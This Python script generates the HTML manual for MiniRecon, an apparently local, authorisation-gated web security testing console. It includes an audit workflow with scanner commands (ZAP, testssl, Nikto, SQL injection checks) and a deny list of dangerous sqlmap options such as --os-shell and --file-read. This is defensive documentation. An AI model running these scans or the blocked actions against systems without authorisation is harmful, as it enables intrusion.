  --sans:-apple-system,BlinkMacSystemFont,"Segoe UI","PingFang SC","Hiragino Sans GB","Microsoft YaHei",sans-serif;
}
*{box-sizing:border-box}
html{scroll-padding-top:78px}
body{
  margin:0;color:var(--text);font:15.5px/1.75 var(--sans);-webkit-font-smoothing:antialiased;
  background:
    radial-gradient(1100px 520px at 18% -8%,rgba(47,227,161,.10),transparent 60%),
    radial-gradient(900px 460px at 92% 2%,rgba(63,182,255,.07),transparent 55%),
    var(--bg);
}
a{color:var(--accent2);text-decoration:none}
a:hover{color:#8fd4ff}
code,.mono{font-family:var(--mono)}
code{font-size:.9em;background:#0a1219;border:1px solid var(--line);border-radius:5px;padding:.08em .38em;color:#bfe7d9}
.top{
  position:sticky;top:0;z-index:30;display:flex;align-items:center;gap:14px;height:52px;padding:0 28px;
  background:rgba(8,11,14,.84);backdrop-filter:blur(14px);border-bottom:1px solid var(--line);
}
.brand{display:inline-flex;align-items:center;gap:9px;color:#e9f4ee;font-weight:650;letter-spacing:.2px}
.brand i{width:9px;height:9px;border-radius:3px;background:var(--accent);box-shadow:0 0 14px rgba(47,227,161,.7)}
.ver{font:11px var(--mono);color:var(--dim2);letter-spacing:.4px}
.top .links{margin-left:auto;display:flex;gap:18px;font-size:13.5px}
.top .links a{color:var(--dim)}
.top .links a:hover{color:var(--text)}
.shell{display:grid;grid-template-columns:236px minmax(0,1fr);gap:48px;max-width:1220px;margin:0 auto;padding:34px 28px 60px}
.side{position:sticky;top:76px;align-self:start;max-height:calc(100vh - 100px);overflow:auto;padding-right:6px}
.grp{font:11px var(--mono);letter-spacing:.16em;color:var(--dim2);margin:14px 10px 6px;text-transform:uppercase}
.grp:first-child{margin-top:2px}
.mitem{display:flex;align-items:center;gap:9px;padding:5px 10px;border-radius:8px;color:#c5d2dc;font-size:14px;border:1px solid transparent}
.mitem:hover{background:#0d151c;color:#fff}
.mtag{font:10.5px var(--mono);color:var(--dim);border:1px solid var(--line2);border-radius:4px;padding:1px 5px;min-width:34px;text-align:center}
.mitem.active{background:rgba(47,227,161,.08);border-color:rgba(47,227,161,.25);color:#eafff6}
.mitem.active .mtag{color:#0b1410;background:var(--accent);border-color:var(--accent)}
.content{min-width:0}
.mnav{display:none}
main{max-width:880px}
.crumb{font-size:12px;color:var(--dim2);margin-bottom:10px;display:flex;gap:7px;align-items:center}
.crumb a{color:var(--dim)}
h1{font-size:clamp(28px,4vw,38px);line-height:1.2;margin:0 0 12px;letter-spacing:-.5px;display:flex;align-items:center;gap:12px;flex-wrap:wrap}
.h1tag{font:13px var(--mono);color:var(--accent);border:1px solid rgba(47,227,161,.35);background:rgba(47,227,161,.07);border-radius:6px;padding:2px 8px}
.pills{display:flex;gap:8px;flex-wrap:wrap;margin:0 0 20px}
.pill{font:11.5px var(--mono);letter-spacing:.02em;color:var(--dim);border:1px solid var(--line2);border-radius:99px;padding:2px 10px}
.pill.ok{color:#8ff0c8;border-color:rgba(47,227,161,.35);background:rgba(47,227,161,.06)}
.pill.warn{color:#ffd48a;border-color:rgba(255,200,87,.3);background:rgba(255,200,87,.05)}
.lead{font-size:16.5px;color:#c9d7e2;margin:0 0 10px;max-width:72ch}
h2{font-size:19px;margin:40px 0 12px;letter-spacing:.2px;display:flex;align-items:center;gap:10px}
h2::before{content:"";width:4px;height:17px;background:var(--accent);border-radius:2px;opacity:.8}
h3{font-size:15.5px;margin:0}
p{margin:10px 0}
.tablewrap{overflow-x:auto;border:1px solid var(--line);border-radius:12px;background:var(--panel)}
table.tbl{width:100%;border-collapse:collapse;font-size:14px;min-width:620px}
table.tbl th{font:11.5px var(--mono);letter-spacing:.06em;color:var(--dim2);text-align:left;padding:10px 14px;border-bottom:1px solid var(--line);background:#0a1015;font-weight:400}
table.tbl td{padding:11px 14px;border-bottom:1px solid #131d25;vertical-align:top}
table.tbl tr:last-child td{border-bottom:0}
table.tbl td:first-child{color:#e7f2eb;white-space:nowrap}
table.tbl .mono{color:#9fc0b6;font-size:12.5px;white-space:nowrap}
table.tbl .wrap{white-space:normal !important;overflow-wrap:anywhere}
.ex{border:1px solid var(--line);border-radius:14px;background:linear-gradient(180deg,#0c141b,#0a1116);margin:14px 0;overflow:hidden}
.exh{display:flex;align-items:center;gap:10px;padding:12px 16px;border-bottom:1px solid #131e26;background:#0b1319}
.exn{font:11px var(--mono);color:var(--accent);border:1px solid rgba(47,227,161,.3);border-radius:5px;padding:1px 6px}
.exb{padding:14px 16px 16px}
.fill{display:grid;grid-template-columns:96px minmax(0,1fr);gap:10px;align-items:baseline;padding:4px 0;font-size:14px}
.fill .k{color:var(--dim);font-size:13px}
.fill code{justify-self:start;max-width:100%;overflow-wrap:anywhere}
pre.cmd{margin:10px 0 0;background:#070c10;border:1px solid #17232c;border-radius:10px;padding:34px 14px 14px;font-size:12.8px;line-height:1.7;color:#cde6da;overflow-x:auto;position:relative}
pre.cmd::before{content:"shell";position:absolute;left:14px;top:9px;font:10.5px var(--mono);letter-spacing:.14em;text-transform:uppercase;color:var(--dim2)}
pre.cmd code{background:none;border:0;padding:0;color:inherit;font-size:12.8px}
.copy{position:absolute;top:8px;right:8px;font:11px var(--mono);color:var(--dim);background:#0d151c;border:1px solid var(--line2);border-radius:6px;padding:3px 8px;cursor:pointer}
.copy:hover{color:var(--accent);border-color:rgba(47,227,161,.4)}
.expect{margin:12px 0 0;font-size:14px;color:#c7d6e0;border-left:3px solid rgba(47,227,161,.5);background:rgba(47,227,161,.04);padding:8px 12px;border-radius:0 8px 8px 0}
.expect b{color:#8ff0c8}
ul.reads,ul.pits{margin:0;padding:0;list-style:none}
ul.reads li{position:relative;padding:7px 0 7px 20px;border-bottom:1px dashed #16222b;font-size:14.5px}
ul.reads li:last-child{border-bottom:0}
ul.reads li::before{content:"";position:absolute;left:6px;top:15px;width:6px;height:6px;border-radius:2px;background:var(--accent);opacity:.7}
ul.reads b{color:#e6f3ec;font-weight:600}
ul.pits li{position:relative;padding:6px 0 6px 22px;font-size:14.5px;color:#c6d3dd}
ul.pits li::before{content:"!";position:absolute;left:4px;top:6px;color:var(--warn);font:12px var(--mono)}
.rel{display:flex;gap:8px;flex-wrap:wrap}
.rel a{font-size:13px;border:1px solid var(--line2);border-radius:99px;padding:4px 12px;color:#cfe6da;background:#0c141a}
.rel a:hover{border-color:rgba(47,227,161,.45);color:#fff}
.rel a span{color:var(--dim2);font-size:11px;margin-right:6px;font-family:var(--mono)}
.note{border:1px solid rgba(255,200,87,.28);background:rgba(255,200,87,.05);border-radius:12px;padding:12px 16px;font-size:14px;margin:18px 0;color:#e8dcc0}
.note b{color:#ffd48a}
.note.ok{border-color:rgba(47,227,161,.28);background:rgba(47,227,161,.05);color:#cdeade}
.note.ok b{color:#8ff0c8}
.hero{padding:6px 0 8px}
.kicker{font:11px var(--mono);letter-spacing:.22em;color:var(--accent);margin:0 0 14px;text-transform:uppercase}
.hero h1{display:block;font-size:clamp(30px,4.4vw,46px);max-width:20em;margin-bottom:14px}
.hero .lead{max-width:66ch}
.quick{display:grid;grid-template-columns:repeat(3,1fr);gap:12px;margin:26px 0 8px}
.q{border:1px solid var(--line);border-radius:12px;background:#0b1218;padding:14px 16px;font-size:13.5px;color:#c4d2dc}
.q b{display:block;color:#ecf7f1;font-size:14px;margin-bottom:5px}
.q .n{font:11px var(--mono);color:var(--accent);margin-bottom:8px}
.q code{font-size:11.8px;overflow-wrap:anywhere}
.gsec{margin-top:36px}
.gsec h2{margin-top:0}
.gcount{font:11px var(--mono);color:var(--dim2);margin-left:auto;letter-spacing:.08em}
.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.card{display:flex;flex-direction:column;gap:6px;border:1px solid var(--line);border-radius:14px;background:linear-gradient(180deg,#0c141b,#0a1015);padding:16px;color:var(--text)}
.card:hover{border-color:rgba(47,227,161,.35)}
.ctag{font:10.5px var(--mono);color:var(--accent);letter-spacing:.04em}
.card h3{font-size:15px}
.card p{font-size:13px;color:var(--dim);margin:0}
.card .cli{font:11.5px var(--mono);color:#96b7ab;background:none;border:0;padding:0;overflow-wrap:anywhere;margin-top:2px}
.route{margin:0;padding:0;list-style:none;counter-reset:r}
.route li{position:relative;padding:8px 0 8px 38px;font-size:14.5px;border-bottom:1px dashed #16222b}
.route li:last-child{border-bottom:0}
.route li::before{counter-increment:r;content:counter(r);position:absolute;left:0;top:9px;width:24px;height:24px;border-radius:50%;background:rgba(47,227,161,.1);color:var(--accent);border:1px solid rgba(47,227,161,.3);font:12px var(--mono);display:grid;place-items:center}
.foot{margin-top:56px;padding-top:18px;border-top:1px solid var(--line);font-size:12px;color:var(--dim2)}
@media (max-width:1000px){
  .shell{display:block;padding:20px 18px 48px}
  .side{display:none}
  .mnav{display:flex;gap:8px;overflow-x:auto;padding:10px 0 12px;border-bottom:1px solid var(--line);margin-bottom:22px;position:sticky;top:52px;background:rgba(8,11,14,.94);z-index:20}
  .mnav .grp{display:none}
  .mnav a{white-space:nowrap;font-size:12.5px;color:var(--dim);border:1px solid var(--line2);border-radius:99px;padding:4px 10px}
  .mnav a.active{color:#0b1410;background:var(--accent);border-color:var(--accent);font-weight:600}
  .top{padding:0 16px;gap:10px}
  .top .ver{display:none}
  .quick{grid-template-columns:1fr}
  .grid{grid-template-columns:1fr 1fr}
}
@media (max-width:640px){
  .grid{grid-template-columns:1fr}
  .fill{grid-template-columns:1fr;gap:2px}
  table.tbl{display:block;min-width:0;font-size:13.5px;background:none}
  table.tbl thead{display:none}
  table.tbl tbody{display:block}
  table.tbl tr{display:block;padding:12px 0;border-bottom:1px solid var(--line)}
  table.tbl tr:last-child{border-bottom:0}
  table.tbl td{display:block;border:0;padding:1px 0;white-space:normal;overflow-wrap:anywhere}
  table.tbl td:nth-child(1){padding-top:0;font-weight:600;color:#e7f2eb}
  table.tbl td:nth-child(2){font-family:var(--mono);font-size:12px;color:#9fc0b6;margin:2px 0 4px}
  table.tbl td:nth-child(3){color:#a9bccb;font-size:13px}
  table.tbl th:nth-child(4),table.tbl td:nth-child(4){display:none}
  .top .links{gap:11px;font-size:12.5px}
  .top .links a:nth-child(3){display:none}
  .brand{font-size:14.5px;gap:7px}
  h1{font-size:26px}
  .hero h1{font-size:30px}
}
@media (prefers-reduced-motion:reduce){*{transition:none!important}}
"""

JS = r"""(() => {
  for (const pre of document.querySelectorAll('pre.cmd')) {
    const btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'copy';
    btn.textContent = '复制';
    btn.addEventListener('click', async () => {
      const clone = pre.cloneNode(true);
      clone.querySelectorAll('.copy').forEach((n) => n.remove());
      const text = clone.textContent.replace(/\s+$/, '');
      try { await navigator.clipboard.writeText(text); }
      catch {
        const ta = document.createElement('textarea');
        ta.value = text; document.body.appendChild(ta); ta.select();
        document.execCommand('copy'); ta.remove();
      }
      btn.textContent = '已复制';
      setTimeout(() => { btn.textContent = '复制'; }, 1200);
    });
    pre.appendChild(btn);
  }
})();
"""


def esc(value) -> str:
    return html.escape(str(value), quote=True)


def modules() -> list[dict]:
    return DATA


def by_slug(slug: str) -> dict | None:
    for module in DATA:
        if module["slug"] == slug:
            return module
    return None


def nav_links(active: str.upper() if False else str) -> str:
    parts = []
    for group in GROUPS:
        parts.append(f'<div class="grp">{esc(group)}</div>')
        for module in DATA:
            if module["group"] != group:
                continue
            href = module.get("href") or f'{module["slug"]}.html'
            cls = "mitem active" if module["slug"] == active else "mitem"
            parts.append(
                f'<a class="{cls}" href="{href}"><span class="mtag">{esc(module["tag"])}</span>{esc(module["name"])}</a>'
            )
    return "\n".join(parts)


def pill_row(module: dict) -> str:
    pills = [f'<span class="pill">{esc(module["group"])}</span>']
    if module.get("auth"):
        pills.append('<span class="pill ok">本地免授权</span>')
        pills.append('<span class="pill warn">公网需授权</span>')
    else:
        pills.append('<span class="pill ok">无需授权</span>')
    return '<div class="pills">' + "".join(pills) + "</div>"


def field_rows(module: dict) -> str:
    rows = []
    for field in module["fields"]:
        rows.append(
            "<tr>"
            f'<td>{field["label"]}</td>'
            f'<td class="mono">{field["default"]}</td>'
            f'<td>{field["how"]}</td>'
            f'<td class="mono">{field["cli"]}</td>'
            "</tr>"
        )
    return (
        '<div class="tablewrap"><table class="tbl"><thead><tr>'
        "<th>字段</th><th>默认 / 留空</th><th>怎么填</th><th>命令行参数</th>"
        "</tr></thead><tbody>" + "".join(rows) + "</tbody></table></div>"
    )


def example_block(module: dict, index: int, example: dict) -> str:
    fills = "".join(
        f'<div class="fill"><span class="k">{esc(k)}</span><code>{v}</code></div>'
        for k, v in example["web"]
    )
    cli = (
        f'<pre class="cmd"><code>{esc(example["cli"])}</code></pre>'
        if example.get("cli")
        else ""
    )
    expect = example.get("expect")
    expect_html = f'<p class="expect"><b>预期：</b>{expect}</p>' if expect else ""
    return (
        '<section class="ex">'
        f'<div class="exh"><span class="exn">{index:02d}</span><h3>{esc(example["title"])}</h3></div>'
        f'<div class="exb">{fills}{cli}{expect_html}</div>'
        "</section>"
    )


def related_links(module: dict) -> str:
    links = []
    for slug in module.get("related", []):
        other = by_slug(slug)
        if not other:
            continue
        href = other.get("href") or f'{other["slug"]}.html'
        links.append(
            f'<a href="{href}"><span>{esc(other["tag"])}</span>{esc(other["name"])}</a>'
        )
    return '<div class="rel">' + "".join(links) + "</div>" if links else ""


def page_body(module: dict) -> str:
    why = "".join(f"<p>{paragraph}</p>" for paragraph in module.get("why", []))
    examples = "".join(
        example_block(module, index, example)
        for index, example in enumerate(module.get("examples", []), 1)
    )
    reads = "".join(f"<li><b>{esc(k)}</b> {v}</li>" for k, v in module.get("read", []))
    pits = "".join(f"<li>{pit}</li>" for pit in module.get("pits", []))
    related = related_links(module)
    note = module.get("note")
    note_html = f'<div class="note">{note}</div>' if note else ""
    return f"""<div class="crumb"><a href="index.html">模块手册</a><span>/</span>{esc(module["group"])}<span>/</span>{esc(module["name"])}</div>
<h1><span class="h1tag">{esc(module["tag"])}</span>{esc(module["name"])}</h1>
{pill_row(module)}
<p class="lead">{module["lead"]}</p>
{why}
{note_html}
<h2>字段怎么填</h2>
{field_rows(module)}
<h2>照这个填</h2>
{examples}
<h2>结果怎么看</h2>
<ul class="reads">{reads}</ul>
<h2>常见坑</h2>
<ul class="pits">{pits}</ul>
<h2>相关模块</h2>
{related}
"""


def shell(active: str, title: str, body: str) -> str:
    return f"""<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{esc(title)}</title>
<link rel="stylesheet" href="assets/docs.css">
</head>
<body>
<header class="top">
  <a class="brand" href="index.html"><i></i>MiniRecon 模块手册</a>
  <span class="ver">{VERSION} · 授权测试控制台</span>
  <nav class="links">
    <a href="index.html">总览</a>
    <a href="workflow.html">自检流程</a>
    <a href="sqlmap-tutorial.html">sqlmap 教程</a>
    <a href="http://127.0.0.1:8764" rel="noreferrer">控制台 ↗</a>
  </nav>
</header>
<div class="shell">
  <aside class="side">{nav_links(active)}</aside>
  <div class="content">
    <nav class="mnav">{nav_links("")}</nav>
    <main>
{body}
    </main>
    <footer class="foot">MiniRecon {VERSION} · 模块手册 · 更新于 {GENERATED} · 仅用于你拥有或已获授权的目标</footer>
  </div>
</div>
<script src="assets/docs.js"></script>
</body>
</html>
"""


def index_body() -> str:
    groups_html = []
    for group in GROUPS:
        cards = []
        for module in DATA:
            if module["group"] != group:
                continue
            href = module.get("href") or f'{module["slug"]}.html'
            cards.append(
                f'<a class="card" href="{href}">'
                f'<span class="ctag">{esc(module["tag"])}</span>'
                f'<h3>{esc(module["name"])}</h3>'
                f'<p>{module["card"]}</p>'
                f'<code class="cli">{esc(module["cli"])}</code>'
                "</a>"
            )
        count = sum(1 for module in DATA if module["group"] == group)
        groups_html.append(
            f'<section class="gsec"><h2>{esc(group)}<span class="gcount">{count} 个模块</span></h2>'
            f'<div class="grid">{"".join(cards)}</div></section>'
        )
    return f"""<section class="hero">
  <p class="kicker">MiniRecon · 模块手册</p>
  <h1>21 个模块：每个都告诉你怎么填、看什么</h1>
  <p class="lead">这套手册按本地控制台的真实字段写：每个模块一页，先讲这个模块在什么时候用，再把「字段怎么填」和三个可照抄的实例摆出来，最后说结果怎么读、哪里会踩坑。</p>
  <div class="note ok"><b>先跑起来：</b>所有例子默认打本地靶场。起靶场 <code>python3 minirecon.py lab start</code>（控制台左下角也有「启动」），再开控制台 <code>python3 minirecon.py web</code> → <a href="http://127.0.0.1:8764">127.0.0.1:8764</a>。</div>
  <div class="quick">
    <div class="q"><span class="n">STEP 1</span><b>起靶场</b><code>python3 minirecon.py lab start</code></div>
    <div class="q"><span class="n">STEP 2</span><b>开控制台</b><code>python3 minirecon.py web</code> → 浏览器打开 127.0.0.1:8764</div>
    <div class="q"><span class="n">STEP 3</span><b>按「侦察 → Web → 注入」走一遍</b>看到卡片后回到本手册对照「结果怎么看」。</div>
  </div>
</section>

{''.join(groups_html)}

<section class="gsec">
  <h2>推荐路线<span class="gcount">从外到里</span></h2>
  <ol class="route">
    <li><b>先侦察：</b>端口扫描（port）→ HTTP 指纹（head）→ 目录爆破（dir）→ 信息泄露（leak）。目标是先画出一张「它有什么」的地图。</li>
    <li><b>再找弱点：</b>XSS 反射（refl）、CORS（cors）、开放重定向（redir）、SSL/TLS（tls/tls2）按需补；能拿到登录态或表单时，SQL 注入（inj）先确认。</li>
    <li><b>确认有洞再深挖：</b>inj 只做检测，确认后把同一个 URL 交给 sqlmap（map），别一上来就 dump 全库。</li>
    <li><b>工具箱收尾：</b>编解码（enc）、JWT（tok）、反向 Shell（rev）只在需要时打开；前两个本地算，最后一个只生成文本。</li>
  </ol>
</section>

<section class="gsec">
  <h2>边界<span class="gcount">先读这段</span></h2>
  <p>MiniRecon 默认只放行本机 / 内网目标；公网目标必须在控制台勾「我已获得目标授权」，命令行要 <code>--authorized</code>（交互终端还要手输主机名，非交互加 <code>--yes</code>）。所有模块只做检测，<b>不做系统接管、文件读写、批量拖库</b>；sqlmap 封装会拦截 <code>--os-shell/--os-pwn/--file-read/--sql-shell/--reg-*</code> 这类参数；反向 Shell 只生成文本，永远不执行。</p>
  <p>控制台和靶场都只绑 <code>127.0.0.1</code>。拿这套东西去打别人的系统不叫学习，叫未授权访问。</p>
</section>

<section class="gsec">
  <h2>工作流<span class="gcount">授权自检 · 5 步</span></h2>
  <p>21 个模块适合「逐点确认」；一次完整自检还要授权范围、外部扫描器和回归对比。完整流程、工具分工和三条外部命令写在：<a href="workflow.html"><b>安全自检流程（授权范围内）</b></a>。</p>
  <p>已装扩展工具：<b>OWASP ZAP 2.17.1</b>、<b>testssl.sh 3.2.5</b>、<b>Nikto 2.6.1</b>。MiniRecon 负责快速检测，ZAP 做蜘蛛 + 主动扫描，testssl 看 TLS 细节，Nikto 做快速核对；nuclei / Burp CE 本轮没装（前者被仓库闸门判 BLOCK，后者是手动 GUI）。</p>
</section>

<section class="gsec">
  <h2>专项教程</h2>
  <p>sqlmap 的参数多、坑也多，单独写了一篇：<a href="sqlmap-tutorial.html">sqlmap 参数怎么填（完整教程）</a>。模块页里的 map 也是它。</p>
</section>
"""


def audit_body() -> str:
    return r"""<div class="crumb"><a href="index.html">模块手册</a><span>/</span>工作流<span>/</span>安全自检</div>
<h1><span class="h1tag">audit</span>安全自检流程</h1>
<div class="pills"><span class="pill">工作流</span><span class="pill ok">仅自有 / 授权目标</span></div>
<p class="lead">扫描器不会替你做决定：MiniRecon 逐点确认，ZAP 做蜘蛛 + 主动扫描，testssl 看 TLS，Nikto 做快速核对；真正值钱的是「授权范围 → 检测 → 人工验证 → 修复 → 回归」这条闭环。</p>
<div class="note"><b>范围红线：</b>只测你拥有或拿到书面授权的目标；生产能换 staging 就先换；没有时间窗、备份和回滚方案，不做主动扫描。</div>

<h2>01 先写授权范围</h2>
<p>把下面这张卡填完再开始。口头授权也算证据，但要落成文字：谁批的、管到哪、什么时候能跑。</p>
<pre class="cmd"><code>项目：&lt;站点名&gt;             环境：staging / prod（prod 需维护窗口）
目标：https://example.com、10.0.0.5:443    排除：/admin、第三方 CDN、支付回调
批准人：&lt;姓名 / 工单号&gt;      时间窗：2026-12-07 20:00–22:00
备份：数据库快照 &lt;id&gt;         回滚：&lt;一键恢复步骤&gt;</code></pre>
<div class="note ok"><b>先练靶场：</b>第一次用 <code>127.0.0.1:8765</code> 跑，确认命令、字段和输出都看懂了，再换 staging。靶场启动：<code>python3 minirecon.py lab start</code>。</div>

<h2>02 五步闭环</h2>
<ol class="route">
  <li><b>侦查：</b>端口扫描（port）→ HTTP 指纹（head）→ Banner（ban）→ 子域（sub）→ 暴露面（exp）。先画「它有什么」。</li>
  <li><b>配置面：</b>目录爆破（dir）→ 信息泄露（leak）→ 开放重定向（redir）→ CORS（cors）→ SSL / TLS（tls / tls2）。找「门没锁」。</li>
  <li><b>输入面：</b>XSS（refl）→ SQL 注入（inj）。只在有参数、有表单的地方试；inj 只确认存在，取数交给 sqlmap。</li>
  <li><b>人工验证：</b>每条 high / medium 自己复现一次，记 URL、参数、载荷、响应片段、时间。复现不了就降级为「待确认」。</li>
  <li><b>修复 + 回归：</b>修完用同一批命令重跑，结果存 <code>audit/YYYY-MM-DD/</code>；只认「旧问题消失、新问题没增加」。</li>
</ol>
<pre class="cmd"><code>mkdir -p audit/$(date +%F) &amp;&amp; cd audit/$(date +%F)
python3 minirecon.py scan &lt;host&gt;:443 --authorized --json &gt; scan.json
python3 minirecon.py fingerprint https://&lt;host&gt;/ --authorized --json &gt; head.json
python3 minirecon.py dirb https://&lt;host&gt;/ --authorized --json &gt; dirb.json
python3 minirecon.py leak https://&lt;host&gt;/ --authorized --json &gt; leak.json
python3 minirecon.py cors https://&lt;host&gt;/api/whoami --authorized --json &gt; cors.json
python3 minirecon.py sqli "https://&lt;host&gt;/search?q=test" --authorized --json &gt; sqli.json</code></pre>
<p class="expect">第一次不要加 <code>--yes</code>：它会让你手输主机名，那一步就是「这真是我的站吗」的确认。确认流程顺了，再考虑脚本化。</p>

<h2>03 三个外部工具怎么分工</h2>
<p>MiniRecon 的 21 个模块是「可解释的单点检测」；外部工具补的是它没有的部分：爬虫广度、主动扫描的载荷组合、TLS 细节和常见配置核对。</p>
<div class="tablewrap"><table class="tbl"><thead><tr><th>工具</th><th>路径 / 版本</th><th>补什么</th><th>一条命令</th></tr></thead><tbody>
<tr><td>MiniRecon</td><td class="mono">minirecon.py（19 模块）</td><td>快速、可解释的单点检测；结果直接给字段和证据</td><td class="mono wrap">python3 minirecon.py scan …</td></tr>
<tr><td>OWASP ZAP</td><td class="mono">/Applications/ZAP.app<br>2.17.1</td><td>蜘蛛 + 被动 / 主动扫描，补爬虫、组合漏洞、CSRF 缺失等</td><td class="mono wrap">zap.sh -cmd -quickurl …</td></tr>
<tr><td>testssl.sh</td><td class="mono">/opt/homebrew/bin/testssl.sh<br>3.2.5</td><td>TLS 协议 / 套件 / 证书链 / HSTS 细节</td><td class="mono wrap">testssl.sh --color 0 https://…</td></tr>
<tr><td>Nikto</td><td class="mono">/opt/homebrew/bin/nikto<br>2.6.1</td><td>快速核对常见配置问题（噪音大，逐条人工核）</td><td class="mono wrap">nikto -h http://… -ask no</td></tr>
</tbody></table></div>
<div class="note"><b>这轮没装的：</b>nuclei 被 <code>repo-vet</code> 判 BLOCK（guarddog 在测试文件里命中疑似外联 URL，属于启发式误报特征，但按「BLOCK 不装」的闸门先放掉）；Burp CE 是手动 GUI，不属于「装完就能跑」的工具。需要时再单独评估。</div>

<h2>04 三条命令，先打靶场</h2>
<p>下面三条 2026-12-07 在本机实测过（靶场 127.0.0.1:8765、example.com）。</p>
<p><b>ZAP 一次性快速扫描</b>（会先下扫描规则，第一次几分钟；结果写 HTML/JSON/XML，看扩展名）：</p>
<pre class="cmd"><code>/Applications/ZAP.app/Contents/Java/zap.sh -cmd -quickurl http://127.0.0.1:8765/ -quickout /tmp/zap-lab.html -quickprogress</code></pre>
<p class="expect"><b>预期：</b>蜘蛛 → 被动 → 主动扫描，最后写报告。对靶场实测报出 Cross Site Scripting (Reflected)、SQL Injection、Absence of Anti-CSRF Tokens、CSP / X-Frame-Options / X-Content-Type-Options 缺失。</p>
<p><b>testssl.sh 看 TLS</b>（纯 HTTP 端口会报 <code>wrong version number</code>，这是预期）：</p>
<pre class="cmd"><code>testssl.sh --color 0 https://example.com</code></pre>
<p class="expect"><b>预期：</b>逐项列出 SSLv2/3、TLS 1.0–1.3、套件、证书链、HSTS。示例站实测：TLS 1.2 正常、TLS 1.0/1.1 仍被标记为 deprecated（该项是服务端配置，不是扫描器的判断）。</p>
<p><b>Nikto 快速核对</b>（噪音大，只当提示）：</p>
<pre class="cmd"><code>nikto -h http://127.0.0.1:8765 -maxtime 120 -ask no</code></pre>
<p class="expect"><b>预期：</b>对靶场 3 秒 7940 个请求，报 6 条缺失安全头 + 1 条 X-Frame-Options 弃用提示；没有 CGI 目录会跳过 CGI 测试。</p>

<h2>05 结果怎么读，漏洞怎么修</h2>
<p>统一按四件事记：<b>严重级别、证据、复现步骤、修复建议</b>。扫描器的 high 不等于可利用；先复现，再定级。</p>
<div class="tablewrap"><table class="tbl"><thead><tr><th>问题</th><th>常见来源</th><th>修法</th></tr></thead><tbody>
<tr><td>安全头缺失</td><td>为通过合规扫描而临时加</td><td>网关 / 框架统一加 CSP（含 frame-ancestors）、HSTS、X-Content-Type-Options、Referrer-Policy、Permissions-Policy</td></tr>
<tr><td>Cookie 属性</td><td>登录态、会话</td><td>HttpOnly + Secure + SameSite=Lax/Strict；别把 token 放 URL</td></tr>
<tr><td>TLS 配置</td><td>旧协议、弱套件</td><td>只留 TLS 1.2/1.3，禁用 1.0/1.1 与 RC4/3DES，证书自动续期</td></tr>
<tr><td>CORS 过宽</td><td>接口跨域</td><td>白名单 Origin；禁止 <code>*</code> 与 credentials 同时出现</td></tr>
<tr><td>开放重定向</td><td>登录回跳、分享链接</td><td>只允许站内相对路径或白名单域名</td></tr>
<tr><td>SQL 注入</td><td>拼接 SQL</td><td>参数化查询 / ORM；关闭详细报错；最小权限数据库账号</td></tr>
<tr><td>反射型 XSS</td><td>搜索、错误页回显</td><td>输出编码 + CSP；别用 innerHTML 拼用户输入</td></tr>
<tr><td>目录 / 备份泄漏</td><td>.git、.env、backup.zip</td><td>删文件 + Web 服务器 deny；部署流水线加检查</td></tr>
<tr><td>依赖 / 密钥</td><td>npm、pip、Git 历史</td><td><code>npm audit</code> / <code>pip-audit</code>；gitleaks 扫历史，泄露即轮换</td></tr>
</tbody></table></div>

<h2>06 报告模板</h2>
<pre class="cmd"><code>标题：反射型 XSS（search?q）
级别：high（已复现）
位置：https://&lt;host&gt;/search?q=&lt;payload&gt;
证据：请求 / 响应片段、截图、时间
复现：1) 打开 … 2) 输入 … 3) 观察 …
影响：会话被窃取 / 钓鱼
修复：输出编码 + CSP；回归结果：已修复</code></pre>
<p>每轮结束把 JSON / HTML 报告存 <code>audit/YYYY-MM-DD/</code>，修复前后各一份；回归只看「旧问题消失 + 新问题没有增加」。</p>

<h2>07 边界</h2>
<ul class="pits">
  <li>未授权目标一律不扫。学校、公司、客户系统不属于你——即使能打开。</li>
  <li>主动扫描会发大量请求：生产必须维护窗口 + 限速；MiniRecon 没有内置限速，自己控制频率。</li>
  <li>别在 prod 上跑 sqlmap <code>--risk=3</code> / <code>--dump</code>；只对确认点、只读参数。</li>
  <li>报告别直接贴公网：常带内部 IP、路径、Cookie、账号线索。</li>
</ul>
"""


def build() -> None:
    assets = HERE / "assets"
    assets.mkdir(exist_ok=True)
    (assets / "docs.css").write_text(CSS, encoding="utf-8")
    (assets / "docs.js").write_text(JS, encoding="utf-8")
    (HERE / "index.html").write_text(
        shell("", "MiniRecon 模块手册 · 21 个模块怎么用", index_body()), encoding="utf-8"
    )
    (HERE / "workflow.html").write_text(
        shell("", "安全自检流程 · MiniRecon 模块手册", audit_body()), encoding="utf-8"
    )
    count = 0
    for module in DATA:
        if module.get("href"):
            continue
        target = HERE / f'{module["slug"]}.html'
        target.write_text(
            shell(module["slug"], f'{module["name"]} · MiniRecon 模块手册', page_body(module)),
            encoding="utf-8",
        )
        count += 1
    print(f"index.html + workflow.html + {count} 个模块页 + assets 已生成")


if __name__ == "__main__":
    build()
